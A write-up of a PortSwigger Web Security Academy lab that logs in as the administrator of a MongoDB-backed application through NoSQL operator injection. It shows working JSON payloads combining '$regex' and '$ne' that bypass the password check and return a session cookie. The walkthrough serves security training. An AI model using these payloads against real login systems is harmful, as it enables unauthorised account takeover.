---
title: "Bypass Authentication via Injection NoSQL Controllers | PortSwigger"
description: >-
  Bypass Authentication via Injection NoSQL Controllers notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypass Authentication via Injection NoSQL Controllers

### Exploiting NoSQL Operator Injection to Bypass Authentication

{% embed URL="https://portswigger.net/web-security/NoSQL-injection/lab-NoSQL-injection-bypass-authentication" %}

**Lab Background**

The connection functionality of this lab is based on a database **MongoDB (NoSQL)**. /
It is vulnerable to ** NoSQL injections via MongoDB** operators.

** Target:**/
Connect to the application as **user `administrator`** without knowing its password.

Valid credentials are provided for a standard user:

* **wiener : peter**

<figure><img src="../../.gitbook/assets/{20190601-DCE3-410B-8676-26CEE7EAFFF2}.png" alt=""><figcaption></figcaption></figure>

**Login Form Behavior**

A login panel is present. /
The request sent to the server via **POST** is in JSON format:

```json
{
    "username":"wiener",
    "password":"peter"
}
```

**Injection attempt with `$ne` operator**

A first idea is to force the administrator to authenticate by indicating that his password is different from x

```json
{
  "username": "administrator",
  "password": { "$ne": "x" }
}
```

This attempt **does not work** in this particular case.

<figure><img src="../../.gitbook/assets/{D656CF81-4BD4-4C69-9223-492E3F47DB1F}.png" alt=""><figcaption></figcaption></figure>

**Contouring with operator `$regex`**

Injection is possible using the **`$regex`** operator, which allows matching patterns on the fields.

**Example functional with user &#x20;** **wiener**

```json
{
  "username": {
    "$regex": "wie.*"
  },
  "password":  "peter"
}
```

This query corresponds to any user whose name starts with `wie`.

**Access as a passwordless administrator**

Without knowing the administrator's password, the following combination can be used:

```json
{
  "username": {
    "$regex": "^a"
  },
  "password": {
    "$ne": "x"
  }
}
```

** Logical interpretation:**

> « Give me a user whose name starts with **a**/
> and whose password **n is not equal to x** »

**Result**

The server accepts the request and responds with a **302 Found**, indicating successful authentication.

A new session cookie is returned:

`Set-Cookie: session=1jnvdOe3aaWIAyrj3WzRRJA1X40Ma1QU`

<figure><img src="../../.gitbook/assets/{1FE316B6-4F4A-458F-A7D8-8CBA0F820A2E}.png" alt=""><figcaption></figcaption></figure>

Access to the application is now carried out as an administrator**
